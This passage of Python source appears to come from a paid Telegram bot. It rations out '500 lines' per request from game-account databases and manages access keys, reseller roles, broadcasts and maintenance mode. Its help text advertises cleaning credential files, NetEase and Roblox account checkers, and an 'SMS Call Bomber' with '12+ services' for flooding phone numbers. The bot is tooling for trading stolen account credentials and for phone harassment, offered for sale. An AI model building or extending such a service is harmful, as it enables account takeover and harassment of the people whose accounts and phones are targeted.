            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n")
            
            for i, line in enumerate(selected_lines, 1):
                f.write(f"{line}\n")

        with open(result_filepath, "rb") as f:
            caption = (
                "🔮 **✨ PREMIUM FILE GENERATED SUCCESSFULLY! ✨** 🔮\n\n"
                "📊 **GENERATION SUMMARY**\n"
                f"┣ 🎮 **Source Game**: `{game}`\n"
                f"┣ 📜 **Lines Generated**: `{lines_to_generate:,}`\n"
                f"┣ 🕐 **Generated On**: `{timestamp}`\n"
                f"┣ 💾 **Database Status**: `{len(remaining_lines):,}` lines available\n"
                f"┣ 🧹 **Cleanup Status**: ✅ Completed\n\n"
                "🛡️ **SECURITY & PRIVACY**\n"
                f"┣ 🔒 **Auto-Expiry**: 5 minutes\n"
                f"┣ 🗑️ **Auto-Deletion**: Enabled\n"
                f"┣ 🛡️ **Data Protection**: Active\n"
                f"┣ ⚡ **Secure Session**: Verified\n\n"
                "🚀 **NEXT STEPS**\n"
                "┣ ⬇️ **Download immediately**\n"
                "┣ ⏳ **File expires in 5:00**\n"
                "┣ 🔄 **Refresh for new generation**\n"
                "┣ 📚 **Manage your data securely**\n\n"
                "⭐ **Thank you for choosing Premium Service!**"
            )
            
            await context.bot.send_document(
                chat_id=query.message.chat_id,
                document=f,
                filename=result_filename,
                caption=caption,
                parse_mode="Markdown"
            )

        if user_id not in USER_STATS:
            USER_STATS[user_id] = {"generations": 0}
        USER_STATS[user_id]["generations"] += 1
        USER_STATS[user_id]["last_active"] = datetime.datetime.now().isoformat()
        save_access()

        asyncio.create_task(delete_generated_file(result_filepath))

        await start(update, context, edit_message_id=query.message.message_id)
        
        logging.info(f"User {user_id} generated {lines_to_generate} lines from {game}. Remaining: {len(remaining_lines)}")

    except Exception as e:
        logging.error(f"Error in generate_file: {e}")
        await current_message.edit_text(
            f"❌ **Generation Failed!**\n\nAn unexpected error occurred. Please try again later.",
            parse_mode="Markdown"
        )

# ========== STATISTICS FUNCTIONS ==========
async def show_stats(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("show_stats called with no effective message.")
        return

    user_id = update.effective_user.id
    user = update.effective_user
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɴɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    user_stats = USER_STATS.get(user_id, {"generations": 0})
    access_info = USER_ACCESS.get(user_id)
    
    if user_id == ADMIN_ID:
        access_status = "**👑 Administrator**"
        expires_text = "♾️ Permanent"
        access_emoji = "👑"
    elif access_info is None and user_id in USER_ACCESS:
        access_status = "**✞ Lifetime Premium**"
        expires_text = "♾️ Never expires"
        access_emoji = "🌟"
    elif access_info and access_info > datetime.datetime.now().timestamp():
        remaining_time = access_info - datetime.datetime.now().timestamp()
        days = int(remaining_time // 86400)
        hours = int((remaining_time % 86400) // 3600)
        access_status = f"**✅ Active Premium**"
        expires_text = f"🗓️ {days}d {hours}h remaining"
        access_emoji = "✅"
    else:
        access_status = "**❌ No Access**"
        expires_text = "🚫 Expired or inactive"
        access_emoji = "❌"
    
    db_stats, total_lines = get_database_stats()
    
    stats_text = (
        f"{access_emoji} **{user.first_name}'s Personal Statistics** {access_emoji}\n\n"
        f"👤 *Your Profile:*\n"
        f"• User ID: `{user_id}`\n"
        f"• Username: @{user.username or 'N/A'}\n"
        f"• Your Role: **{USER_ROLES.get(user_id, 'user').capitalize()}**\n\n"
        f"🔐 *Access Details:*\n"
        f"• Status: {access_status}\n"
        f"• Expires: {expires_text}\n\n"
        f"📊 *Your Usage:*\n"
        f"• Total Generations: **{user_stats.get('generations', 0)}**\n"
        f"• Last Active: *{user_stats.get('last_active', 'Never')[:10] if user_stats.get('last_active') else 'Never'}*\n\n"
        f"🗄️ *Overall Database Info:*\n"
        f"• Total Lines Available (Bot-wide): **{total_lines:,}**\n"
        f"• Lines per Generation: **500**\n"
    )

    if update.callback_query:
        await update.callback_query.message.edit_text(stats_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]]), parse_mode="Markdown")
    else:
        await update.message.reply_text(stats_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]]), parse_mode="Markdown")

async def database_status(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("database_status called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return
        
    db_stats, total_lines = get_database_stats()
    
    status_text = "💾 **ᴇɴʜᴀɴᴄᴇ ᴅᴀᴛᴀʙᴀsᴇ sᴛᴀᴛᴜs ʀᴇᴘᴏʀᴛ** 📊\n\n"
    
    for db_name, count in db_stats.items():
        status = "🟢 ʜᴇᴀʟᴛʜʏ" if count > 1000 else "🟡 ᴍᴏᴅᴇʀᴀᴛᴇ" if count > 100 else "🔴 ʟᴏᴡ" if count > 0 else "⚫ ᴇᴍᴘᴛʏ"
        status_text += f"• {status}: **{db_name}** ({count:,} lines)\n"
        
        file_path = DATABASE_FILES[db_name]
        try:
            file_size = os.path.getsize(file_path) if os.path.exists(file_path) else 0
            size_mb = file_size / (1024 * 1024)
            status_text += f"  - *Lines*: **{count:,}**\n"
            status_text += f"  - *Size*: **{size_mb:.2f} MB**\n\n"
        except Exception as e:
            status_text += f"⚠️ **{db_name}** - Error reading file info: {e}\n\n"

    status_text += f"✨ *Overall Summary:*\n"
    status_text += f"• Total Lines Across All Databases: **{total_lines:,}**\n"
    status_text += f"• Databases with Content: **{len([x for x in db_stats.values() if x > 0])}/{len(DATABASE_FILES)}**\n"
    status_text += f"• Estimated Total Generations Possible (at 500 lines/gen): **{total_lines // 500:,}**\n"
    
    keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(status_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(status_text, reply_markup=reply_markup, parse_mode="Markdown")

# ========== USER MANAGEMENT FUNCTIONS ==========
async def user_list(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("user_list called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return
    
    if not USER_ACCESS:
        message_text = "📋 **No users found in the system.**"
    else:
        user_text = "👥 **User List Overview** 👥\n\n"
        active_count = 0
        
        for user_id_in_list, access_info in USER_ACCESS.items():
            current_role = USER_ROLES.get(user_id_in_list, "user")
            status_emoji = ""
            if current_role == "owner":
                status = "👑 ᴏᴡɴᴇʀ"
                status_emoji = "👑"
            elif current_role == "reseller":
                status = "💼 ʀᴇsᴇʟʟᴇʀ"
                status_emoji = "💼"
            else:
                if access_info is None:
                    status = "✞ ʟɪғᴇᴛɪᴍᴇ"
                    status_emoji = "✞"
                elif access_info and access_info > datetime.datetime.now().timestamp():
                    remaining = access_info - datetime.datetime.now().timestamp()
                    days = int(remaining // 86400)
                    status = f"✅ Active ({days}d left)"
                    status_emoji = "✅"
                else:
                    status = "❌ Expired"
                    status_emoji = "❌"
            
            generations = USER_STATS.get(user_id_in_list, {}).get("generations", 0)
            
            user_text += f"🆔 **User ID**: `{user_id_in_list}` {status_emoji}\n"
            user_text += f"  *Role*: **{status}**\n"
            user_text += f"  *Generations*: **{generations}**\n\n"

            if access_info is None or (access_info and access_info > datetime.datetime.now().timestamp()):
                active_count += 1
        
        user_text += f"📊 *Summary*: **{active_count}** active users out of **{len(USER_ACCESS)}** total."
        message_text = user_text
    
    keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def revoke_access(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("revoke_access called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return
    
    AWAITING_REVOKE_USER.add(user_id)
    message_text = (
        "🔴 **Revoke User Access** 🔴\n\n"
        "Please send the *User ID* of the person whose access you wish to revoke.\n"
        "✨ *Example*: `123456789` (numbers only).\n\n"
        "⚠️ *Note*: You cannot revoke administrator access through this function."
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_revoke_user(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_REVOKE_USER:
        return
    
    try:
        user_id_to_revoke = int(update.message.text.strip())
        
        if user_id_to_revoke == ADMIN_ID:
            await update.message.reply_text("❌ **Operation Failed!** You cannot revoke administrator access.", parse_mode="Markdown")
        elif user_id_to_revoke in USER_ACCESS:
            del USER_ACCESS[user_id_to_revoke]
            USER_ROLES[user_id_to_revoke] = "user"
            save_access()
            await update.message.reply_text(f"✅ **Success!** Access for user `{user_id_to_revoke}` has been revoked. Their role has been reset to 'user'.", parse_mode="Markdown")
            logging.info(f"Admin revoked access for user {user_id_to_revoke}")
        else:
            await update.message.reply_text(f"❌ **User Not Found!** User `{user_id_to_revoke}` is not in the access list.", parse_mode="Markdown")
    except ValueError:
        await update.message.reply_text("❌ **Invalid Input!!** Please send a valid User ID (numbers only).", parse_mode="Markdown")
    
    AWAITING_REVOKE_USER.discard(user_id)
    await admin_panel(update, context)

async def send_announcement(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("send_announcement called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return
    
    AWAITING_ANNOUNCEMENT.add(user_id)
    message_text = (
        "📣 **Broadcast Announcement** 📣\n\n"
        "Please send the message you wish to broadcast to *all* bot users (inAceqteing those with expired access).\n\n"
        "✨ *Keep it concise for best readability!*"
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_announcement(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_ANNOUNCEMENT:
        return
    
    announcement = update.message.text
    sent_count = 0
    failed_count = 0
    
    progress_msg = await update.message.reply_text("📡 **ʙʀᴏᴀᴅᴄᴀsᴛɪɴɢ ᴀɴɴᴏᴜɴᴄᴇᴍᴇɴᴛ...** ᴛʜɪs ᴍᴀʏ ᴛᴀᴋᴇ ᴀ ᴍᴏᴍᴇɴᴛ.", parse_mode="Markdown")
    
    for user_id_to_send in USER_ACCESS.keys():
        try:
            await context.bot.send_message(
                chat_id=int(user_id_to_send),
                text=f"**📢 ᴏғғɪᴄɪᴀʟ ᴀɴɴᴏᴜɴᴄᴇᴍᴇɴᴛ**\n\n{announcement}\n\n— *{BOT_DISPLAY_NAME}*",
                parse_mode="Markdown"
            )
            sent_count += 1
            await asyncio.sleep(0.1)
        except Exception as e:
            failed_count += 1
            logging.debug(f"Failed to send announcement to {user_id_to_send}: {e}")
    
    await progress_msg.edit_text(
        f"✅ **Announcement Sent!** ✅\n\n"
        f"• Successfully delivered to: **{sent_count} users**\n"
        f"• Failed to deliver to: **{failed_count} users**\n"
        f"• Total users processed: **{len(USER_ACCESS)}**",
        parse_mode="Markdown"
    )
    
    AWAITING_ANNOUNCEMENT.discard(user_id)
    await admin_panel(update, context)

# ========== HELP FUNCTION ==========
async def show_help(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("show_help called with no effective message.")
        return

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɴɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɴɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    help_text = (
        "— **ʜᴇʟᴘ ᴀɴᴅ ɪɴғᴏʀᴍᴀᴛɪᴏɴ** —\n\n"
        "• *ʜᴏᴡ ᴛᴏ ᴜsᴇ ᴛʜᴇ ɢᴇɴᴇʀᴀᴛᴏʀ:*\n"
        "➢ ᴏʙᴛᴀɪɴ ʏᴏᴜʀ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss ᴋᴇʏ ғʀᴏᴍ **@cluddydumpy**.\n"
        "➣ ᴛᴀᴘ ᴛʜᴇ '♨️ ᴜsᴇ ᴀᴄᴄᴇss ᴋᴇʏ' ʙᴜᴛᴛᴏɴ ᴘʀᴇᴍɪᴜᴍ ᴀᴄᴄᴇss.\n"
        "➢ ᴏɴᴄᴇ ᴀᴄᴛɪᴠᴀᴛᴇᴅ, ʏᴏᴜ ᴄᴀɴ sᴛᴀʀᴛ ɢᴇɴᴇʀᴀᴛɪɴɢ ᴘʀᴇᴍɪᴜᴍ ғɪʟᴇs ᴜsɪɴɢ ᴛʜᴇ '📂 ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs' ᴏᴘᴛɪᴏɴ.\n"
        "➣ ᴇxᴘʟᴏʀᴇ ᴛʜᴇ '🔐 ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛᴏʀ' ᴛᴏ ᴘʀᴏᴛᴇᴄᴛ ʏᴏᴜʀ ᴘʏᴛʜᴏɴ sᴏᴜʀᴄᴇ.\n"
        "➣ ᴜsᴇ ᴛʜᴇ '🛠️ URL & Duplicate Remover' ᴛᴏ ᴄʟᴇᴀɴ ᴜᴘ ᴄʀᴇᴅᴇɴᴛɪᴀʟ ғɪʟᴇs.\n"
        "➣ ᴜsᴇ ᴛʜᴇ '💣 SMS Call Bomber' ғᴏʀ ᴀᴅᴠᴀɴᴄᴇᴅ sᴍs ᴀɴᴅ ᴄᴀʟʟ ʙᴏᴍʙɪɴɢ.\n"
        "➣ ᴜsᴇ ᴛʜᴇ '🔍 Account Checkers' ғᴏʀ ɴᴇᴛᴇᴀsᴇ ᴀɴᴅ ʀᴏʙʟᴏx ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋɪɴɢ.\n\n"
        "— *ᴘʀᴇᴍɪᴜᴍ ᴋᴇʏ ғᴇᴀᴛᴜʀᴇs:* —\n"
        "➣ ɢᴇɴᴇʀᴀᴛᴇs **500 ʟɪɴᴇs** ᴘᴇʀ ʀᴇǫᴜᴇsᴛs.\n"
        "➢ ɢᴇɴᴇʀᴀᴛᴇᴅ ʟɪɴᴇs ᴀʀᴇ **ᴀᴜᴛᴏᴍᴀᴛɪᴄᴀʟʟʏ ᴅᴀᴛᴀʙᴀsᴇ ᴀғᴛᴇʀ ᴅᴇʟɪᴠᴇʀʏ.\n"
        "➣ ᴀᴄᴄᴇss ʏᴏᴜʀ **ᴘᴇʀsᴏɴᴀʟ ᴜsᴀɢᴇ sᴛᴀᴛɪsᴛɪᴄs** ᴀᴛ ᴀɴʏ ᴛɪᴍᴇ.\n"
        "➣ ɢᴇɴᴇʀᴀᴛᴇᴅ ғɪʟᴇs ᴀʀᴇ **ᴀᴜᴛᴏᴍᴀᴛɪᴄᴀʟʟʏ ᴅᴇʟᴇᴛᴇᴅ ᴀғᴛᴇʀ 5 ᴍɪɴᴜᴛᴇs** ғᴏʀ ʏᴏᴜʀ sᴇᴄᴜʀɪᴛʏ.\n"
        "➢ ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛɪᴏɴ ᴡɪᴛʜ **ᴍᴜʟᴛɪᴘʟᴇ ᴍᴇᴛʜᴏᴅs ᴀɴᴅ ʟᴀʏᴇʀs** ᴏғ ᴇɴᴄᴏᴇɪɴɢ.\n"
        "➢ ᴜʀʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ ғᴏʀ **ᴄʟᴇᴀɴɪɴɢ ᴄʀᴇᴅᴇɴᴛɪᴀʟ ғɪʟᴇs**.\n"
        "➢ ᴀᴅᴠᴀɴᴄᴇᴅ sᴍs ᴀɴᴅ ᴄᴀʟʟ ʙᴏᴍʙᴇʀ ᴡɪᴛʜ **12+ sᴇʀᴠɪᴄᴇs**.\n"
        "➢ ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀs ғᴏʀ **ɴᴇᴛᴇᴀsᴇ ᴀɴᴅ ʀᴏʙʟᴏx**.\n\n"
        "⌫ ғᴏʀ ᴀɴʏ ғᴜʀᴛʜᴇʀ sᴜᴘᴘᴏʀᴛ ᴏʀ ɪɴǫᴜɪʀɪᴇs, ᴘʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ ᴛʜᴇ ᴀᴅᴍɪɴɪsᴛʀᴀᴛᴏʀ **@cluddydumpy**."
    )
    keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(help_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(help_text, reply_markup=reply_markup, parse_mode="Markdown")

# ========== BACK TO MAIN MENU ==========
async def back_to_main_menu(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    AWAITING_KEY_INPUT.discard(user_id)
    AWAITING_REVOKE_USER.discard(user_id)
    AWAITING_ANNOUNCEMENT.discard(user_id)
    AWAITING_KEY_DURATION.discard(user_id)
    AWAITING_DELETE_KEY.discard(user_id)
    AWAITING_KEY_COUNT.discard(user_id)
    AWAITING_ROLE_USER_ID.discard(user_id)
    AWAITING_ROLE_SELECTION.pop(user_id, None)
    AWAITING_FEEDBACK.discard(user_id)
    AWAITING_FILE_UPLOAD.discard(user_id)
    AWAITING_NETEASE_FILE.discard(user_id)
    AWAITING_ROBLOX_FILE.discard(user_id)
    AWAITING_SMS_NUMBER.discard(user_id)
    AWAITING_SMS_AMOUNT.discard(user_id)
    AWAITING_SMS_SERVICES.discard(user_id)
    AWAITING_CUSTOM_SENDER.discard(user_id)
    AWAITING_CUSTOM_MESSAGE.discard(user_id)
    
    context.user_data.pop('enc_method', None)
    context.user_data.pop('enc_count', None)
    context.user_data.pop('keys_to_generate_count', None)
    context.user_data.pop('enc_page', None)
    context.user_data.pop('remover_option', None)
    context.user_data.pop('sms_target_number', None)
    context.user_data.pop('sms_amount', None)
    context.user_data.pop('sms_selected_services', None)
    context.user_data.pop('sms_sender_name', None)
    context.user_data.pop('sms_message', None)
    
    if update.callback_query:
        await update.callback_query.answer("Returning to main menu...", show_alert=False)
        await start(update, context, edit_message_id=update.callback_query.message.message_id)
    else:
        await start(update, context)

# ========== MAINTENANCE FUNCTIONS ==========
async def show_maintenance_options(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("show_maintenance_options called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await current_message.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return

    current_status = "**✅ ON**" if MAINTENANCE_MODE else "**❌ OFF**"
    message_text = f"🛠️ **Maintenance Mode Control** 🛠️\n\n" \
                   f"*Current Status*: {current_status}\n\n" \
                   "Please select an action:"
    
    keyboard = [
        [InlineKeyboardButton("✅ ᴛᴜʀɴ ᴏɴ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴍᴏᴅᴇ", callback_data="admin_turn_on_maintenance")],
        [InlineKeyboardButton("❌ ᴛᴜʀɴ ᴏғғ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴍᴏᴅᴇ", callback_data="admin_turn_off_maintenance")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def admin_turn_on_maintenance(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        await update.callback_query.answer("❌ Access Denied!", show_alert=True)
        return
    
    global MAINTENANCE_MODE
    if not MAINTENANCE_MODE:
        MAINTENANCE_MODE = True
        await update.callback_query.answer("Maintenance Mode is now ON", show_alert=True)
        if update.callback_query:
            await update.callback_query.message.edit_text(
                "🛠️ **Maintenance Mode is now: ON** ✅\n\n"
                "Most bot features are now disabled for regular users. Only admin commands remain active. Remember to turn it OFF when done!",
                parse_mode="Markdown"
            )
        elif update.message:
            await update.message.reply_text(
                "🛠️ **Maintenance Mode is now: ON** ✅\n\n"
                "Most bot features are now disabled for regular users. Only admin commands remain active. Remember to turn it OFF when done!",
                parse_mode="Markdown"
            )
    else:
        await update.callback_query.answer("Maintenance Mode is already ON", show_alert=True)
    
    await admin_panel(update, context)

async def admin_turn_off_maintenance(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        await update.callback_query.answer("❌ Access Denied!", show_alert=True)
        return
    
    global MAINTENANCE_MODE
    if MAINTENANCE_MODE:
        MAINTENANCE_MODE = False
        await update.callback_query.answer("Maintenance Mode is now OFF", show_alert=True)
        if update.callback_query:
            await update.callback_query.message.edit_text(
                "🛠️ **Maintenance Mode is now: OFF** ❌\n\n"
                "The bot is now fully operational for all users! Get back to generating!",
                parse_mode="Markdown"
            )
        elif update.message:
            await update.message.reply_text(
                "🛠️ **Maintenance Mode is now: OFF** ❌\n\n"
                "The bot is now fully operational for all users! Get back to generating!",
                parse_mode="Markdown"
            )
    else:
        await update.callback_query.answer("Maintenance Mode is already OFF", show_alert=True)
    
    await admin_panel(update, context)

# ========== DELETE KEY FUNCTION ==========
async def prompt_delete_single_key(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("prompt_delete_single_key called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await current_message.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return

    AWAITING_DELETE_KEY.add(user_id)
    message_text = (
        "🗑️ **Delete Single Access Key** 🗑️\n\n"
        "Please send the *exact* key you wish to remove from the system.\n"
        "This will delete it from both active and used key lists.\n\n"
        "*Example*: `ᑭᖇEᗰIᑌᗰ-123456`"
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(
            text=message_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    else:
        await current_message.reply_text(
            message_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )

async def handle_delete_key(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_DELETE_KEY:
        return

    key_to_delete = update.message.text.strip()

    if key_to_delete in ACCESS_KEYS:
        del ACCESS_KEYS[key_to_delete]
        save_access()
        await update.message.reply_text(f"✅ **Key Deleted!**\n\nKey `{key_to_delete}` has been successfully removed from active keys.", parse_mode="Markdown")
        logging.info(f"Admin {user_id} deleted key: {key_to_delete} from available keys.")
    elif key_to_delete in USED_KEYS:
        USED_KEYS.discard(key_to_delete)
        save_access()
        await update.message.reply_text(f"✅ **Used Key Removed!**\n\nKey `{key_to_delete}` has been successfully removed from the used keys list.", parse_mode="Markdown")
        logging.info(f"Admin {user_id} removed used key: {key_to_delete}.")
    else:
        await update.message.reply_text(f"❌ **Key Not Found!**\n\nKey `{key_to_delete}` was not found in either active or used keys. Please check for typos.", parse_mode="Markdown")
    
    AWAITING_DELETE_KEY.discard(user_id)
    await admin_panel(update, context)

# ========== ROLE MANAGEMENT FUNCTIONS ==========
async def admin_manage_roles(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("admin_manage_roles called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return

    message_text = "👥 **ᴍᴀɴᴀɢᴇ ʀᴏʟᴇs** 👥\n\nsᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ:"
    keyboard = [
        [InlineKeyboardButton("📝 ᴀssɪɢɴ/ᴄʜᴀɴɢᴇ ᴜsᴇʀ ʀᴏʟᴇ", callback_data="admin_prompt_role_user_id")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def admin_prompt_role_user_id(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("admin_prompt_role_user_id called with no effective message.")
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
